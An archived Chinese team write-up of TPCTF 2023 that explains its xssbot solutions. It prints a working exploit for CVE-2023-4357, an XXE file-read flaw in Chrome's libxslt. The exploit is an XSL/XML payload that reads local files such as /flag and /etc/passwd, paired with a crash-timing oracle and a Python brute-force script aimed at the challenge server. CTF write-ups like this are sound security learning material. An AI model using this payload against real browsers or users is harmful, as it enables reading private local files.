---
title: 本文标题 ： 2023 TPCTF WP
author: Drunkbaby
blog_name: Drunkbaby's Blog
blog_url: https://drun1baby.top/
source_url: https://drun1baby.top/2023/11/28/2023-TPCTF-WP
published_at: '2023-11-28'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Hexo Theme Keep
summary: Hexo Theme Keep
license: 版权归原作者所有
content_hash: sha256:0cc84c9c7ff1ff56a10816cddc328934941dddb5937434b6364b15de961c4617
---

> **原文标题**：本文标题 ： 2023 TPCTF WP
> **作者 / 博客**：Drunkbaby（[Drunkbaby's Blog](https://drun1baby.top/)）
> **原文链接**：<https://drun1baby.top/2023/11/28/2023-TPCTF-WP>
> **发布日期**：2023-11-28 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

- Nepnep yyds！

# 2023 TPCTF WP

## xssbot | SOLVED | working : 晚风

看着像用前几天爆出来的这个CVE-2023-4357来任意文件读取，本地复现ing…done!

payload

![](./images/01.webp)

魔改自：<https://github.com/xcanwin/CVE-2023-4357-Chrome-XXE>

![](./images/02.webp)

## Xssbot but no Internet | SOLVED | working : LemonPrefect，晚风

BOT 接受一个文件并使用 Chrome 无头浏览器进行访问，根据 Dockerfile 可知其 flag 位于 `/flag`。因此使用最近释出的针对 <116.0.5845.96 版本 Chrome 的 libxslt 任意文件包含漏洞处理。

默认情况下，Chrome 对跨域做了严格的限制，但针对于 XSL 样式表中利用 `document()` 包含的外部文件没有做严格限定。因此可以利用这部分进行文件包含。

> <https://github.com/xcanwin/CVE-2023-4357-Chrome-XXE>

由于靶机并不能出网，所以无法直接发起请求外带出文件。分析 BOT 的代码发现其在 `driver.get` 方法中访问上传的文件并 catch 了所有错误。因此尝试使 `get` 方法产生异常。

此处使用一个超长的 url 重定向使 Chrome 崩溃从而产生一个 `selenium.common.exceptions.TimeoutException`。

```xml
<?xml version="1.0" encoding="UTF-8"?>
<?xml-stylesheet type="text/xsl" href="?#"?>
<!DOCTYPE div [
  <!-- <!ENTITY passwd_p        "file:///etc/passwd">
  <!ENTITY passwd_c SYSTEM "file:///etc/passwd"> -->
  <!-- <!ENTITY sysini_p        "file:///c:/windows/system.ini"> -->
  <!ENTITY sysini_c SYSTEM "file:///flag">
]>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:copy-of select="document('')"/>
    <body xmlns="http://www.w3.org/1999/xhtml">
      <div style="display:none">
        <!-- <p class="&passwd_p;">&passwd_c;</p> -->
        <p class="flag">&sysini_c;</p>
      </div>
      <div style="width:40rem" id="r" />
      <script>
        document.querySelector('#r').innerHTML = `
remote web url:    &lt;textarea style="width:100%;height:1rem">${location.href}&lt;/textarea>&lt;br/>&lt;br/>`;
        var text = "";
        document.querySelectorAll('p').forEach(p => {
            flag = p.innerText
            if(flag.startsWith("LEMON_HIT_FLAG")){
                var total = 0;
                for(var i = 0; i &lt; 10000000000000; i++){
                    total += i.toString();
                    history.pushState(0, 0, total);
                }
            }
          document.querySelector('#r').innerHTML += `
local file path:   &lt;textarea style="width:100%;height:1rem">${ p.className }&lt;/textarea>&lt;br/>
local file content:&lt;textarea style="width:100%;height:6rem">${ p.innerHTML }&lt;/textarea>&lt;br/>&lt;br/>`;
        });

      </script>
    </body>
  </xsl:template>
</xsl:stylesheet>
```

EXP

```py
from pwn import *
import threading

sem = threading.Semaphore(6)
now = "TPCTF{"
should_be_next = False

def push(slice: str):
    global now
    global should_be_next
    now = slice
    should_be_next = True

def task(attempt: str):
    global now
    global should_be_next
    sem.acquire()
    if should_be_next:
        sem.release()
        return
    proc = remote("202.112.238.82", "23379")
    proc.sendlineafter(b"File name:", b"lemon.svg")
    proc.sendafter(b"Input your file:", open(
        "./test.svg", "rb").read().replace(b"LEMON_HIT_FLAG", attempt.encode()))
    print(f"[*] Trying {attempt}")
    proc.sendline(b"EOF")
    proc.recvuntil(b"Now browsing your website...\n")
    message = proc.recvline().decode().strip()
    proc.close()
    print(f"[*] Message: {message}")
    if "ERROR" in message:
        print(f"[*] Tried `{attempt}' success as {message}.")
        push(attempt)
    elif "Bye" in message:
        print(f"[x] Tried `{attempt}' failed as {message}.")
    else:
        print(message)
    sem.release()

if __name__ == "__main__":
    alphabets = "0123456789abcdefghijklmnopqrstuvwxyz_-ABCDEFGHIJKLMNOPQRSTUVWXYZ'{}"
    while not now.endswith("}"):
        threads = []
        should_be_next = False
        for alphabet in alphabets:
            attempt = now + alphabet
            t = threading.Thread(target=task, args=(attempt,))
            threads.append(t)
            t.start()
        for t in threads:
            t.join()
        print(now)
```

![](./images/03.webp)

## walk off the earth | SOLVED| working : So1，Drunkbaby，LemonPrefect

应出题人要求隐去 WP

![](./images/04.webp)

## walk off the solar system | SO1VED | working : Drunkbaby，LemonPrefect

请参照 walk off the earth，所用方法和脚本都一致，在此不再赘述。

![](./images/05.png)
